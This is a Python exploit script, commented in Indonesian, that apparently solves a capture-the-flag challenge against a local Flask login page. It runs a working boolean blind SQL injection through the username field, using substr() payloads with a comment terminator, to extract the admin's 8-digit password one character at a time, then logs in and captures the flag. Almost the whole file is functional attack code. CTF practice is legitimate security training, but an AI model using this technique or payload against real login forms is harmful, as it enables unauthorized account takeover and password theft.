import requests
import string
import sys

# Konfigurasi Target
URL = "http://127.0.0.1:5000/"  # Sesuaikan dengan alamat server Flask kamu
PASSWORD_LENGTH = 8
CHARSET = string.digits # Karena hint-nya "8 digit", kita hanya scan angka 0-9

def solve_blind_sqli():
    print(f"[*] Target: {URL}")
    print(f"[*] Memulai serangan Blind SQL Injection...")
    print(f"[*] Mencari password {PASSWORD_LENGTH} digit user 'admin'...\n")

    found_password = ""

    # Loop untuk setiap posisi karakter (1 sampai 8)
    for i in range(1, PASSWORD_LENGTH + 1):
        char_found = False
        
        # Loop untuk mencoba setiap kemungkinan karakter (0-9)
        for char in CHARSET:
            # PAYLOAD BLIND SQLI (SQLite)
            # Logika: Jika karakter pada posisi 'i' adalah 'char', maka return True (Login Sukses)
            # Kita inject di username, lalu gunakan komen (--) untuk mematikan sisa query asli
            payload = f"admin' AND substr(password, {i}, 1) = '{char}' --"
            
            data = {
                'username': payload,
                'password': 'sembarang_karena_dikomen' 
            }

            try:
                r = requests.post(URL, data=data)
                
                # Indikator Boolean Baru:
                # Jika SQL True (user ditemukan), app cek password -> return "Password salah!"
                # Jika SQL False (user tidak ditemukan), app return "User tidak ditemukan!"
                if "Password salah!" in r.text:
                    found_password += char
                    sys.stdout.write(f"\r[+] Password ditemukan sejauh ini: {found_password}")
                    sys.stdout.flush()
                    char_found = True
                    break
            
            except requests.exceptions.ConnectionError:
                print("\n[!] Gagal koneksi ke server. Pastikan app.py berjalan!")
                return

        if not char_found:
            print(f"\n[!] Gagal menemukan karakter di posisi {i}. Mungkin bukan hanya angka?")
            return

    print(f"\n\n[SUCCESS] Password Lengkap: {found_password}")
    get_flag(found_password)

def get_flag(password):
    print("[*] Melakukan login dengan password asli untuk mengambil Flag...")
    data = {
        'username': 'admin',
        'password': password
    }
    r = requests.post(URL, data=data)
    
    if "THPCTF" in r.text:
        # Parsing kasar untuk mengambil flag dari HTML (atau print saja response nya)
        start = r.text.find("THPCTF{")
        end = r.text.find("}", start) + 1
        flag = r.text[start:end]
        print(f"\n----------------------------------------")
        print(f"CAPTURED FLAG: {flag}")
        print(f"----------------------------------------")
    else:
        print("[!] Login berhasil tapi Flag tidak ditemukan di response body.")

if __name__ == "__main__":
    solve_blind_sqli()
